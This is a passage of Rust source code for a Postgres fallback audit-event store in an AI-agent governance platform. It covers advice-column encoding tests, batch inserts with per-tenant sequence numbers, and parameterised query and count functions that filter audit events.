        assert_eq!(decode_advice_column(raw), vec![raw.to_string()]);
    }

    #[test]
    fn encode_empty_vec_is_empty_string() {
        // Cheap downstream `is_empty()` filter relies on this; allocating
        // `"[]"` per audit row would be wasted bytes for the common case.
        assert_eq!(encode_advice_column(&[]), "");
    }

    #[test]
    fn encode_decode_roundtrip_preserves_internal_commas() {
        // Advice values containing
        // commas (e.g. require_hitl directives) must not split across array
        // elements during the storage round-trip.
        let original = vec![
            "require_hitl:approvals=2,timeout=600".to_string(),
            "rate_limit:tier=gold,burst=100".to_string(),
        ];
        let encoded = encode_advice_column(&original);
        let decoded = decode_advice_column(&encoded);
        assert_eq!(decoded, original);
    }

    #[test]
    fn encode_produces_json_array_shape() {
        // The dashboard / log inspectors expect JSON-array shape for non-empty
        // advice. If someone refactors `encode_advice_column` to use a
        // different separator, this test fails loudly.
        let encoded = encode_advice_column(&["a".to_string(), "b".to_string()]);
        assert!(
            encoded.starts_with('[') && encoded.ends_with(']'),
            "non-empty advice must encode as a JSON array, got: {encoded}"
        );
    }

    #[test]
    fn encode_single_element_then_decode_does_not_split_on_comma() {
        // Single advice value that contains commas: the JSON form must
        // wrap it as one element. If we accidentally fell back to the
        // legacy comma-join writer this would decode to two elements.
        let original = vec!["a,b,c".to_string()];
        let encoded = encode_advice_column(&original);
        let decoded = decode_advice_column(&encoded);
        assert_eq!(
            decoded, original,
            "single element with commas must not split"
        );
        assert_eq!(decoded.len(), 1);
    }
}

/// First-time-seen tracker for the Postgres-fallback dimension-drop
/// warning. Dedup key is `tenant_id`. The Postgres write path is the dev/test
/// fallback; production runs against ClickHouse. Operators who accidentally
/// point production at Postgres should see one loud warning per tenant, not
/// one warning per audit batch.
///
/// Uses the same `Lazy<DashMap<...>>` pattern as the dimension-collision
/// warn (see `crates/agentum-authz/src/policy.rs:427`).
static DIMENSION_DROP_WARNED_TENANTS: once_cell::sync::Lazy<dashmap::DashMap<String, ()>> =
    once_cell::sync::Lazy::new(dashmap::DashMap::new);

/// Emit a `WARN` log the FIRST time we observe non-empty `dimensions` on the
/// Postgres fallback path for a given `tenant_id`. Subsequent calls for the
/// same tenant are silent. The Postgres path drops the dimension projection
/// today (parallel to how it drops `tags` parity with ClickHouse on the
/// minor-column edges); the warning surfaces the deviation in logs so
/// misconfigured deployments are diagnosable.
fn warn_postgres_drops_dimensions(tenant_id: &str, n_dims: usize) {
    if DIMENSION_DROP_WARNED_TENANTS
        .insert(tenant_id.to_owned(), ())
        .is_none()
    {
        tracing::warn!(
            tenant_id,
            n_dims,
            "Postgres audit fallback drops dimensions silently; production uses ClickHouse. \
             (This warning fires once per tenant_id per process.)"
        );
    }
}

/// Test-only probe — has the `tenant_id` already been warned for?
#[cfg(test)]
pub(crate) fn is_postgres_dimension_drop_warned(tenant_id: &str) -> bool {
    DIMENSION_DROP_WARNED_TENANTS.contains_key(tenant_id)
}

/// Test-only reset — empties the dedup set so tests don't interfere with
/// each other through this process-global state.
#[cfg(test)]
pub(crate) fn reset_postgres_dimension_drop_warned() {
    DIMENSION_DROP_WARNED_TENANTS.clear();
}

#[async_trait]
impl AuditStore for DbAuditStore {
    async fn write_batch(&self, events: &[AuditEvent]) -> Result<(), AgentumError> {
        if events.is_empty() {
            return Ok(());
        }

        // Postgres fallback drops `AuditEvent.dimensions`. Fire one
        // dedup'd warning per tenant on first encounter. Production uses
        // ClickHouse where `dim_overflow` is populated; this path is the
        // dev/test fallback.
        for ev in events {
            if !ev.dimensions.is_empty() {
                warn_postgres_drops_dimensions(&ev.tenant_id, ev.dimensions.len());
            }
        }

        // Allocate per-tenant monotonic sequence numbers.
        // We allocate a contiguous block [next_seq, next_seq+N) inside a
        // transaction. Since FOR UPDATE doesn't work with aggregates, we
        // use an advisory lock on the tenant ID to serialize allocations.
        let tenant_id = &events[0].tenant_id;

        // Start a transaction
        let mut tx = self.pool.begin().await?;

        // Advisory lock on tenant (prevents concurrent sequence allocation)
        // Convert tenant_id to bigint for advisory lock (hash to i64)
        let lock_key: i64 = {
            use std::hash::{Hash, Hasher};
            let mut hasher = std::collections::hash_map::DefaultHasher::new();
            tenant_id.hash(&mut hasher);
            hasher.finish() as i64
        };
        sqlx::query("SELECT pg_advisory_xact_lock($1)")
            .bind(lock_key)
            .execute(&mut *tx)
            .await?;

        // Allocate sequence block (now safe with advisory lock)
        let next_seq: i64 = sqlx::query_scalar(
            "SELECT COALESCE(MAX(sequence_no), 0) + 1 \
             FROM audit_events \
             WHERE tenant_id = $1",
        )
        .bind(tenant_id)
        .fetch_one(&mut *tx)
        .await?;

        // Clone events and assign sequence numbers
        let mut events_with_seq: Vec<AuditEvent> = events.to_vec();
        for (i, ev) in events_with_seq.iter_mut().enumerate() {
            ev.sequence_no = Some((next_seq + i as i64) as u64);
        }

        // Build a single multi-row INSERT with explicit $N placeholders.
        // sqlx::QueryBuilder<Any> emits `?` style which PostgreSQL rejects;
        // numbered params work correctly with AnyPool backed by PostgreSQL.
        // 31 original + 12 enriched metadata (migration 076) + 1 (agent_user_id)
        // + 3 cedar-observability (policy_hash, advice, decision_source)
        // + 1 (target_tenant_id) + 4 silent-drop closes
        // (operator_id, span_id, parent_span_id, risk_decomposition) = 40.
        const COLS: usize = 40;
        let n = events_with_seq.len();
        let placeholders: Vec<String> = (0..n)
            .map(|i| {
                let base = i * COLS;
                let params: Vec<String> = (1..=COLS).map(|j| format!("${}", base + j)).collect();
                format!("({})", params.join(","))
            })
            .collect();
        let sql = format!(
            "INSERT INTO audit_events \
             (event_id, event_type, ts, tenant_id, agent_id, session_id, actor, tool, \
              resource, outcome, rule_id, risk_score, detail, user_id, user_email, user_trust, \
              resource_id, trace_id, sequence_no, \
              log_timestamp, severity, classification, source_ip, request_id, \
              http_context, before_value, after_value, changed_fields, \
              operator_email, operator_role, tags, agent_user_id, \
              policy_hash, advice, decision_source, target_tenant_id, \
              operator_id, span_id, parent_span_id, risk_decomposition) \
             VALUES {} ON CONFLICT DO NOTHING",
            placeholders.join(","),
        );

        let mut q = sqlx::query(&sql);
        for ev in &events_with_seq {
            let detail = serde_json::to_string(&ev.detail).map_err(AgentumError::Serialization)?;
            let http_context = ev
                .http_context
                .as_ref()
                .and_then(|c| serde_json::to_string(c).ok());
            let before_value = ev
                .before_value
                .as_ref()
                .and_then(|v| serde_json::to_string(v).ok());
            let after_value = ev
                .after_value
                .as_ref()
                .and_then(|v| serde_json::to_string(v).ok());
            let changed_fields = ev.changed_fields.as_ref().map(|f| f.join(","));
            let tags = ev.tags.as_ref().and_then(|t| serde_json::to_string(t).ok());
            let severity_str = ev
                .severity
                .as_ref()
                .map(|s| format!("{s:?}").to_uppercase());
            let classification_str = ev
                .classification
                .as_ref()
                .map(|c| format!("{c:?}").to_lowercase());
            q = q
                .bind(ev.event_id.to_string())
                .bind(ev.event_type.to_string())
                .bind(ev.ts.to_rfc3339())
                .bind(&ev.tenant_id)
                .bind(&ev.agent_id)
                .bind(&ev.session_id)
                .bind(&ev.actor)
                .bind(&ev.tool)
                .bind(&ev.resource)
                // F-14 — canonicalize on the Postgres/SQLite fallback too so
                // dev/test fixtures store the same 7-value vocabulary as the
                // ClickHouse path. Idempotent (canonical → canonical no-op).
                // The Postgres column list is a curated subset that does not
                // carry `outcome_raw`; the chokepoint has already captured the
                // raw value into `ev.outcome_raw` for the ClickHouse path.
                .bind(crate::outcome::canonical_outcome(&ev.outcome).into_owned())
                .bind(&ev.rule_id)
                .bind(ev.risk_score as f64)
                .bind(detail)
                .bind(&ev.user_id)
                .bind(&ev.user_email)
                .bind(&ev.user_trust)
                .bind(&ev.resource_id)
                .bind(&ev.trace_id)
                .bind(ev.sequence_no.map(|s| s as i64))
                // ── Migration 076: enriched metadata ──────────────────────
                .bind(ev.log_timestamp.to_rfc3339())
                .bind(severity_str)
                .bind(classification_str)
                .bind(&ev.source_ip)
                .bind(&ev.request_id)
                .bind(http_context)
                .bind(before_value)
                .bind(after_value)
                .bind(changed_fields)
                .bind(&ev.operator_email)
                .bind(&ev.operator_role)
                .bind(tags)
                .bind(&ev.agent_user_id)
                // ── policy_hash, advice, decision_source ──
                .bind(&ev.policy_hash)
                // Encode advice via the shared helper so Postgres,
                // SQLite, and ClickHouse all write an identical shape that
                // `decode_advice_column` round-trips. See
                // `encode_advice_column` for the empty-Vec / infallibility
                // semantics — duplicated inline encoding has been removed.
                .bind(encode_advice_column(&ev.advice))
                .bind(&ev.decision_source)
                // ── target_tenant_id (None → empty string). Mirrors
                // the ClickHouse convention so a same-tenant event lands
                // as `''` and the OR-widened query plan ignores it. ──
                .bind(ev.target_tenant_id.clone().unwrap_or_default())
                // ── Close the silent-drop on observability
                // fields. `risk_decomposition` is JSON-serialised; the
                // other three are bound as nullable text. Order MUST
                // match the INSERT column list above. ──
                .bind(&ev.operator_id)
                .bind(&ev.span_id)
                .bind(&ev.parent_span_id)
                .bind(
                    ev.risk_decomposition
                        .as_ref()
                        .and_then(|d| serde_json::to_string(d).ok()),
                );
        }
        q.execute(&mut *tx).await?;

        tx.commit().await?;
        Ok(())
    }

    async fn query(
        &self,
        tenant_id: Option<&str>,
        agent_id: Option<&str>,
        event_type: Option<&str>,
        event_types: &[String],
        from: Option<DateTime<Utc>>,
        to: Option<DateTime<Utc>>,
        user_email: Option<&str>,
        user_trust: Option<&str>,
        resource_id: Option<&str>,
        tool: Option<&str>,
        tool_patterns: &[String],
        workspace_id: Option<&str>,
        project_id: Option<&str>,
        dim: &HashMap<String, String>,
        limit: u32,
        offset: i64,
        include_inbound_super_admin: bool,
        decision_source: Option<&str>,
        turn_id: Option<&str>,
        agent_user_id: Option<&str>,
        session_id: Option<&str>,
        mcp_server_id: Option<&str>,
        user_tier: Option<&str>,
    ) -> Result<Vec<AuditEvent>, AgentumError> {
        self.query_refined(
            tenant_id,
            agent_id,
            event_type,
            event_types,
            from,
            to,
            user_email,
            user_trust,
            resource_id,
            tool,
            tool_patterns,
            workspace_id,
            project_id,
            dim,
            limit,
            offset,
            include_inbound_super_admin,
            decision_source,
            turn_id,
            agent_user_id,
            session_id,
            mcp_server_id,
            user_tier,
            &AuditFeedRefine::default(),
        )
        .await
    }

    async fn query_refined(
        &self,
        tenant_id: Option<&str>,
        agent_id: Option<&str>,
        event_type: Option<&str>,
        event_types: &[String],
        from: Option<DateTime<Utc>>,
        to: Option<DateTime<Utc>>,
        user_email: Option<&str>,
        user_trust: Option<&str>,
        resource_id: Option<&str>,
        tool: Option<&str>,
        tool_patterns: &[String],
        workspace_id: Option<&str>,
        project_id: Option<&str>,
        dim: &HashMap<String, String>,
        limit: u32,
        offset: i64,
        include_inbound_super_admin: bool,
        decision_source: Option<&str>,
        turn_id: Option<&str>,
        agent_user_id: Option<&str>,
        session_id: Option<&str>,
        mcp_server_id: Option<&str>,
        user_tier: Option<&str>,
        refine: &AuditFeedRefine,
    ) -> Result<Vec<AuditEvent>, AgentumError> {
        // Validate the dim filter shape so error parity with ClickHouse
        // holds (same 400-class surface for tests / dev / SQLite).
        // The Postgres path does NOT have `dim_<key>` columns —
        // the materialised projection lives on ClickHouse only. We
        // therefore reject (rather than silently widen) any non-empty
        // dim filter once shape-validated: returning all rows would be
        // a quiet correctness footgun for any caller using the Postgres
        // fallback (dev/test). Wrap as `DimensionNotMaterialized` so the
        // API layer maps it to 400 with the offending name.
        validate_dim_filters(dim)?;
        if let Some((key, _)) = dim.iter().next() {
            return Err(AgentumError::DimensionNotMaterialized {
                dim_name: key.clone(),
            });
        }
        // Build the WHERE clause dynamically to stay cross-DB compatible.
        // `? IS NULL OR col = ?` is not portable across SQL dialects; use explicit pushes.
        let mut conditions: Vec<String> = Vec::new();
        let mut param_idx: usize = 1;
        // tenant_id is always the first condition when present. When
        // `include_inbound_super_admin` is true, widen to also match rows
        // whose `target_tenant_id` equals the caller's tenant. Bind the
        // tenant value twice in the bind sequence below to satisfy both
        // placeholders.
        if tenant_id.is_some() {
            if include_inbound_super_admin {
                conditions.push(format!(
                    "(tenant_id = ${} OR target_tenant_id = ${})",
                    param_idx,
                    param_idx + 1
                ));
                param_idx += 2;
            } else {
                conditions.push(format!("tenant_id = ${param_idx}"));
                param_idx += 1;
            }
        }
        if agent_id.is_some() {
            conditions.push(format!("agent_id = ${param_idx}"));
            param_idx += 1;
        }
        if event_type.is_some() {
            conditions.push(format!("event_type = ${param_idx}"));
            param_idx += 1;
        }
        // Multi-value `event_types` filter. Each entry is
        // validated against `VALID_EVENT_TYPES` (same whitelist the single
        // `event_type` param uses) and bound positionally, so the value is
        // never interpolated. Composes (AND) with the single `event_type`
        // filter above when both are set.
        if !event_types.is_empty() {
            let mut placeholders: Vec<String> = Vec::with_capacity(event_types.len());
            for et in event_types {
                if !VALID_EVENT_TYPES.contains(&et.as_str()) {
                    return Err(AgentumError::AuditQuery(format!(
                        "unknown event_type: {et}"
                    )));
                }
                placeholders.push(format!("${param_idx}"));
                param_idx += 1;
            }
            conditions.push(format!("event_type IN ({})", placeholders.join(",")));
        }
        if from.is_some() {
            conditions.push(format!("ts >= ${param_idx}"));
            param_idx += 1;
        }
        if to.is_some() {
            conditions.push(format!("ts <= ${param_idx}"));
            param_idx += 1;
        }
        if user_email.is_some() {
            conditions.push(format!("user_email = ${param_idx}"));
            param_idx += 1;
        }
        if user_trust.is_some() {
            conditions.push(format!("user_trust = ${param_idx}"));
            param_idx += 1;
        }
        if resource_id.is_some() {
            conditions.push(format!("resource_id = ${param_idx}"));
            param_idx += 1;
        }
        // Single-value `tool` filter. The Postgres path binds
        // the value, so `%` selects `LIKE` vs `=` for the predicate but the
        // value itself is never interpolated.
        if let Some(t) = tool {
            if t.contains('%') {
                conditions.push(format!("tool LIKE ${param_idx}"));
            } else {
                conditions.push(format!("tool = ${param_idx}"));
            }
            param_idx += 1;
        }
        // Multi-pattern `tool` filter (OR-of-LIKEs).
        if !tool_patterns.is_empty() {
            let ors: Vec<String> = tool_patterns
                .iter()
                .map(|_| {
                    let p = format!("tool LIKE ${param_idx}");
                    param_idx += 1;
                    p
                })
                .collect();
            conditions.push(format!("({})", ors.join(" OR ")));
        }
        // Opt-in scope narrowing. Historical rows have NULL
        // `workspace_id`/`project_id` and are excluded by `=` against
        // NULL, which is the desired behaviour for a narrowed query.
        if workspace_id.is_some() {
            conditions.push(format!("workspace_id = ${param_idx}"));
            param_idx += 1;
        }
        if project_id.is_some() {
            conditions.push(format!("project_id = ${param_idx}"));
            param_idx += 1;
        }
        // LOG-R1c — `decision_source` is a real Postgres column
        // (migration 092). `turn_id` is ClickHouse-only (this legacy
        // Postgres path never projects it — reads surface None), so the
        // param is accepted for signature parity but adds no predicate here.
        if decision_source.is_some() {
            conditions.push(format!("decision_source = ${param_idx}"));
            param_idx += 1;
        }
        let _ = turn_id;
        // SUC-UI-1a — identity/session pivot filters. `session_id` and
        // `agent_user_id` are real Postgres columns (persisted in `write_batch`
        // above), so they push a bound predicate. `mcp_server_id` / `user_tier`
        // are ClickHouse-only columns not present in the Postgres schema, so
        // they are accepted for signature parity but add no predicate here
        // (mirrors `turn_id`).
        if agent_user_id.is_some() {
            conditions.push(format!("agent_user_id = ${param_idx}"));
            param_idx += 1;
        }
        if session_id.is_some() {
            conditions.push(format!("session_id = ${param_idx}"));
            param_idx += 1;
        }
        // U2 — operator-feed refinements (hide simulations / free text).
        let (refine_conds, refine_text) = sql_feed_refine_conditions(refine, &mut param_idx)?;
        conditions.extend(refine_conds);
        let _ = mcp_server_id;
        let _ = user_tier;
        let where_clause = if conditions.is_empty() {
            String::new()
        } else {
            format!("WHERE {}", conditions.join(" AND "))
        };
        let sql = format!(
            "SELECT COALESCE(event_id,'') AS event_id, event_type, ts, \
             COALESCE(tenant_id,'{sys_tid}') AS tenant_id, \
             COALESCE(target_tenant_id,'') AS target_tenant_id, \
             COALESCE(agent_id,'') AS agent_id, COALESCE(session_id,'') AS session_id, \
             COALESCE(actor,'') AS actor, COALESCE(tool,'') AS tool, \
             COALESCE(resource,'') AS resource, COALESCE(outcome,'') AS outcome, \
             COALESCE(rule_id,'') AS rule_id, CAST(COALESCE(risk_score,0.0) AS DOUBLE PRECISION) AS risk_score, \
             COALESCE(detail,'{{}}') AS detail, \
             COALESCE(user_id,'') AS user_id, COALESCE(user_email,'') AS user_email, \
             COALESCE(user_trust,'') AS user_trust, COALESCE(resource_id,'') AS resource_id, \
             COALESCE(trace_id,'') AS trace_id, \
             sequence_no, \
             COALESCE(severity,'') AS severity, \
             COALESCE(classification,'') AS classification, \
             COALESCE(source_ip,'') AS source_ip, \
             COALESCE(request_id,'') AS request_id, \
             COALESCE(policy_hash,'') AS policy_hash, \
             COALESCE(advice,'') AS advice, \
             COALESCE(decision_source,'') AS decision_source, \
             COALESCE(span_id,'') AS span_id, \
             COALESCE(parent_span_id,'') AS parent_span_id, \
             COALESCE(agent_user_id,'') AS agent_user_id \
             FROM audit_events {} ORDER BY ts DESC LIMIT ${param_idx} OFFSET ${}",
            where_clause,
            param_idx + 1,
            sys_tid = agentum_core::SYSTEM_TENANT_ID_STR,
        );

        let from_str = from.map(|d| d.to_rfc3339());
        let to_str = to.map(|d| d.to_rfc3339());

        #[derive(sqlx::FromRow)]
        struct AuditRow {
            event_id: String,
            event_type: String,
            ts: String,
            tenant_id: String,
            target_tenant_id: String,
            agent_id: String,
            session_id: String,
            actor: String,
            tool: String,
            resource: String,
            outcome: String,
            rule_id: String,
            risk_score: f64,
            detail: String,
            user_id: String,
            user_email: String,
            user_trust: String,
            resource_id: String,
            trace_id: String,
            sequence_no: Option<i64>,
            severity: String,
            classification: String,
            source_ip: String,
            request_id: String,
            policy_hash: String,
            advice: String,
            decision_source: String,
            span_id: String,
            parent_span_id: String,
            // SUC-UI-1a follow — `agent_user_id` is a real Postgres/SQLite
            // column (persisted in `write_batch`). `mcp_server_id` / `user_tier`
            // are ClickHouse-only and are not projected on this legacy path
            // (surfaced as None below, matching the `let _ =` guard on filters).
            agent_user_id: String,
        }

        let mut q = sqlx::query_as::<_, AuditRow>(&sql);
        if let Some(v) = tenant_id {
            // Bind tenant value twice when widening so both `tenant_id`
            // and `target_tenant_id` placeholders see the same value.
            q = q.bind(v);
            if include_inbound_super_admin {
                q = q.bind(v);
            }
        }
        if let Some(v) = agent_id {
            q = q.bind(v);
        }
        if let Some(v) = event_type {
            q = q.bind(v);
        }
        // Bind each `event_types` entry in WHERE-push order.
        for et in event_types {
            q = q.bind(et.clone());
        }
        if let Some(ref v) = from_str {
            q = q.bind(v);
        }
        if let Some(ref v) = to_str {
            q = q.bind(v);
        }
        if let Some(v) = user_email {
            q = q.bind(v);
        }
        if let Some(v) = user_trust {
            q = q.bind(v);
        }
        if let Some(v) = resource_id {
            q = q.bind(v);
        }
        // Bind the `tool` value (and each `tool_patterns` entry)
        // in the same order the WHERE predicates were pushed.
        if let Some(v) = tool {
            q = q.bind(v.to_string());
        }
        for p in tool_patterns {
            q = q.bind(p.clone());
        }
        // Bind opt-in scope narrowing params (mirrors WHERE
        // clause order above).
        if let Some(v) = workspace_id {
            q = q.bind(v);
        }
        if let Some(v) = project_id {
            q = q.bind(v);
        }
        // LOG-R1c — bind `decision_source` in WHERE-push order.
        if let Some(v) = decision_source {
            q = q.bind(v);
        }
        // SUC-UI-1a — bind `agent_user_id` / `session_id` in WHERE-push order.
        if let Some(v) = agent_user_id {
            q = q.bind(v);
        }
        if let Some(v) = session_id {
            q = q.bind(v);
        }
        // U2 — bind the free-text LIKE pattern in WHERE-push order.
        if let Some(ref v) = refine_text {
            q = q.bind(v.clone());
        }
        q = q.bind(limit as i64).bind(offset);

        let rows = q.fetch_all(&self.pool).await?;

        let mut events = Vec::with_capacity(rows.len());
        for row in rows {
            use agentum_core::models::audit::AuditEventType;

            let etype =
                AuditEventType::from_str(&row.event_type).map_err(AgentumError::AuditQuery)?;

            let detail: serde_json::Value = serde_json::from_str(&row.detail)
                .unwrap_or(serde_json::Value::Object(Default::default()));

            let event_id = uuid::Uuid::parse_str(&row.event_id).unwrap_or_default();

            let ts = row
                .ts
                .parse::<DateTime<Utc>>()
                .unwrap_or_else(|_| Utc::now());

            let rule_id = if row.rule_id.is_empty() {
                None
            } else {
                Some(row.rule_id)
            };
            // Surface decision-trace fields. Comma-joined empty
            // string → empty Vec (not a single-element vec containing "").
            let advice = if row.advice.is_empty() {
                Vec::new()
            } else {
                decode_advice_column(&row.advice)
            };

            events.push(AuditEvent {
                event_id,
                event_type: etype,
                log_timestamp: ts,
                ts,
                tenant_id: row.tenant_id,
                // Collapse empty-string column → None to preserve the
                // "absent vs explicitly-set-to-empty" distinction at the
                // Rust boundary. Same-tenant events round-trip as None.
                target_tenant_id: if row.target_tenant_id.is_empty() {
                    None
                } else {
                    Some(row.target_tenant_id)
                },
                // DbAuditStore is the legacy Postgres path and
                // does not project the new scope columns. Forward-only
                // writers populate them via the resolver; legacy reads
                // surface them as None.
                workspace_id: None,
                project_id: None,
                agent_id: row.agent_id,
                session_id: row.session_id,
                actor: row.actor,
                tool: row.tool,
                resource: row.resource,
                outcome: row.outcome,
                // F-14 — Postgres fallback does not persist the raw outcome
                // column; it canonicalizes `outcome` on write.
                outcome_raw: None,
                rule_id,
                policy_hash: row.policy_hash,
                advice,
                decision_source: row.decision_source,
                risk_score: row.risk_score as f32,
                severity: if row.severity.is_empty() {
                    None
                } else {
                    serde_json::from_value(serde_json::Value::String(row.severity)).ok()
                },
                classification: if row.classification.is_empty() {
                    None
                } else {
                    serde_json::from_value(serde_json::Value::String(row.classification)).ok()
                },
                request_id: if row.request_id.is_empty() {
                    None
                } else {
                    Some(row.request_id)
                },
                source_ip: if row.source_ip.is_empty() {
                    None
                } else {
                    Some(row.source_ip)
                },
                http_context: None,
                before_value: None,
                after_value: None,
                changed_fields: None,
                operator_id: None,
                operator_email: None,
                operator_role: None,
                tags: None,
                risk_decomposition: None,
                detail,
                user_id: if row.user_id.is_empty() {
                    None
                } else {
                    Some(row.user_id)
                },
                user_email: if row.user_email.is_empty() {
                    None
                } else {
                    Some(row.user_email)
                },
                user_trust: if row.user_trust.is_empty() {
                    None
                } else {
                    Some(row.user_trust)
                },
                // SUC-UI-1a follow — `agent_user_id` is now projected from the
                // Postgres/SQLite column. Collapse "" → None to preserve the
                // "absent vs present" distinction (mirrors user_id/user_email).
                agent_user_id: if row.agent_user_id.is_empty() {
                    None
                } else {
                    Some(row.agent_user_id)
                },
                // `user_tier` / `mcp_server_id` are ClickHouse-only columns not
                // present in the Postgres/SQLite schema; this legacy read path
                // cannot project them.
                user_tier: None,
                // W14: this read path does not project the MCP server id.
                mcp_server_id: None,
                resource_id: if row.resource_id.is_empty() {
                    None
                } else {
                    Some(row.resource_id)
                },
                trace_id: if row.trace_id.is_empty() {
                    None
                } else {
                    Some(row.trace_id)
                },
                // LOG-R1b: the Postgres write path persists span_id /
                // parent_span_id (they exist in the schema since migration
                // 070 and are bound in the INSERT above), but the read path
                // previously hardcoded None. Collapse "" → None to preserve
                // the "absent vs present" distinction, mirroring the sibling
                // nullable-string columns (request_id / source_ip / trace_id).
                span_id: if row.span_id.is_empty() {
                    None
                } else {
                    Some(row.span_id)
                },
                parent_span_id: if row.parent_span_id.is_empty() {
                    None
                } else {
                    Some(row.parent_span_id)
                },
                sequence_no: row.sequence_no.map(|s| s as u64),
                // Legacy Postgres fallback does not select these
                // ClickHouse-only columns; surface None so consumers don't
                // mistake "not selected" for "explicitly null on disk".
                governing_revision_id: None,
                governing_revision_hash: None,
                acl_resolver_resolved_at: None,
                // Postgres fallback does not project the
                // dedicated cache/HITL columns; defaults preserve the
                // "not selected" semantics.
                hitl_grant_id: None,
                cache_hit: false,
                // eP1a: Postgres fallback does not project turn_id; None.
                turn_id: None,
                // eP1b: Postgres fallback does not project latency_ms; None.
                latency_ms: None,
                // eP1f: Postgres fallback does not project token/cost; None.
                prompt_tokens: None,
                completion_tokens: None,
                cost_usd: None,
                // Y06: Postgres fallback does not project pii_key_id;
                // default to None (same "not selected" convention).
                pii_key_id: None,
                field_sensitivity: std::collections::HashMap::new(),
                field_labels: std::collections::HashMap::new(),
                dimensions: std::collections::BTreeMap::new(),
            });
        }

        Ok(events)
    }

    async fn count(
        &self,
        tenant_id: Option<&str>,
        agent_id: Option<&str>,
        event_type: Option<&str>,
        event_types: &[String],
        from: Option<DateTime<Utc>>,
        to: Option<DateTime<Utc>>,
        user_email: Option<&str>,
        user_trust: Option<&str>,
        resource_id: Option<&str>,
        tool: Option<&str>,
        tool_patterns: &[String],
        workspace_id: Option<&str>,
        project_id: Option<&str>,
        dim: &HashMap<String, String>,
        allowed_projects: &[String],
        decision_source: Option<&str>,
        turn_id: Option<&str>,
        agent_user_id: Option<&str>,
        session_id: Option<&str>,
        mcp_server_id: Option<&str>,
        user_tier: Option<&str>,
    ) -> Result<u64, AgentumError> {
        self.count_refined(
            tenant_id,
            agent_id,
            event_type,
            event_types,
            from,
            to,
            user_email,
            user_trust,
            resource_id,
            tool,
            tool_patterns,
            workspace_id,
            project_id,
            dim,
            allowed_projects,
            decision_source,
            turn_id,
            agent_user_id,
            session_id,
            mcp_server_id,
            user_tier,
            &AuditFeedRefine::default(),
        )
        .await
    }

    async fn count_refined(
        &self,
        tenant_id: Option<&str>,
        agent_id: Option<&str>,
        event_type: Option<&str>,
        event_types: &[String],
        from: Option<DateTime<Utc>>,
        to: Option<DateTime<Utc>>,
        user_email: Option<&str>,
        user_trust: Option<&str>,
        resource_id: Option<&str>,
        tool: Option<&str>,
        tool_patterns: &[String],
        workspace_id: Option<&str>,
        project_id: Option<&str>,
        dim: &HashMap<String, String>,
        allowed_projects: &[String],
        decision_source: Option<&str>,
        turn_id: Option<&str>,
        agent_user_id: Option<&str>,
        session_id: Option<&str>,
        mcp_server_id: Option<&str>,
        user_tier: Option<&str>,
        refine: &AuditFeedRefine,
    ) -> Result<u64, AgentumError> {
        // Mirror `query`: validate shape and refuse non-empty dim on
        // the Postgres path (dim_* columns are ClickHouse-only).
        validate_dim_filters(dim)?;
        if let Some((key, _)) = dim.iter().next() {
            return Err(AgentumError::DimensionNotMaterialized {
                dim_name: key.clone(),
            });
        }
        let mut conditions: Vec<String> = Vec::new();
        let mut param_idx: usize = 1;
        if tenant_id.is_some() {
            conditions.push(format!("tenant_id = ${param_idx}"));
            param_idx += 1;
        }
        if agent_id.is_some() {
            conditions.push(format!("agent_id = ${param_idx}"));
            param_idx += 1;
        }
        if event_type.is_some() {
            conditions.push(format!("event_type = ${param_idx}"));
            param_idx += 1;
        }
        // Multi-value `event_types` filter, mirroring `query` so
        // paginated `total` reflects the same `event_type IN (...)`.
        if !event_types.is_empty() {
            let mut placeholders: Vec<String> = Vec::with_capacity(event_types.len());
            for et in event_types {
                if !VALID_EVENT_TYPES.contains(&et.as_str()) {
                    return Err(AgentumError::AuditQuery(format!(
                        "unknown event_type: {et}"
                    )));
                }
                placeholders.push(format!("${param_idx}"));
                param_idx += 1;
            }
            conditions.push(format!("event_type IN ({})", placeholders.join(",")));
        }
        if from.is_some() {
            conditions.push(format!("ts >= ${param_idx}"));
            param_idx += 1;
        }
        if to.is_some() {
            conditions.push(format!("ts <= ${param_idx}"));
            param_idx += 1;
        }
        if user_email.is_some() {
            conditions.push(format!("user_email = ${param_idx}"));
            param_idx += 1;
        }
        if user_trust.is_some() {
            conditions.push(format!("user_trust = ${param_idx}"));
            param_idx += 1;
        }
        if resource_id.is_some() {
            conditions.push(format!("resource_id = ${param_idx}"));
            param_idx += 1;
        }
        // Match the `tool` predicate shape `query` uses so
        // paginated `total` reflects the same narrowing.
        if let Some(t) = tool {
            if t.contains('%') {
                conditions.push(format!("tool LIKE ${param_idx}"));
            } else {
                conditions.push(format!("tool = ${param_idx}"));
            }
            param_idx += 1;
        }
        if !tool_patterns.is_empty() {
            let ors: Vec<String> = tool_patterns
                .iter()
                .map(|_| {
                    let p = format!("tool LIKE ${param_idx}");
                    param_idx += 1;
                    p
                })
                .collect();
            conditions.push(format!("({})", ors.join(" OR ")));
        }
        // Match the WHERE shape `query` uses so paginated
        // `total` reflects the same narrowing.
        if workspace_id.is_some() {
            conditions.push(format!("workspace_id = ${param_idx}"));
            param_idx += 1;
        }
        if project_id.is_some() {
            conditions.push(format!("project_id = ${param_idx}"));
            param_idx += 1;
        }
        // Operator scope predicate.
        // Empty slice → tenant-wide access; no predicate added.
        // Non-empty slice → `project_id IN (?, ?, ...)`, mirroring
        // the post-filter applied at the handler level so paginated
        // `total` cannot exceed what's visible after post-filtering.
        if !allowed_projects.is_empty() {
            let placeholders: Vec<String> = (0..allowed_projects.len())
                .map(|_| {
                    let p = format!("${param_idx}");
                    param_idx += 1;
                    p
                })
                .collect();
            conditions.push(format!("project_id IN ({})", placeholders.join(",")));
        }
        // LOG-R1c — mirror `query`: `decision_source` is a real Postgres
        // column; `turn_id` is ClickHouse-only so it adds no predicate here.
        if decision_source.is_some() {
            conditions.push(format!("decision_source = ${param_idx}"));
            param_idx += 1;
        }
        let _ = turn_id;
        // SUC-UI-1a — mirror `query`: `session_id` / `agent_user_id` are real
        // Postgres columns; `mcp_server_id` / `user_tier` are ClickHouse-only
        // and add no predicate on this path.
        if agent_user_id.is_some() {
            conditions.push(format!("agent_user_id = ${param_idx}"));
            param_idx += 1;
        }
        if session_id.is_some() {
            conditions.push(format!("session_id = ${param_idx}"));
            param_idx += 1;
        }
        // U2 — operator-feed refinements (hide simulations / free text).
        let (refine_conds, refine_text) = sql_feed_refine_conditions(refine, &mut param_idx)?;
        conditions.extend(refine_conds);
        let _ = mcp_server_id;
        let _ = user_tier;
        let _ = param_idx;
        let where_clause = if conditions.is_empty() {
            String::new()
        } else {
            format!("WHERE {}", conditions.join(" AND "))
        };
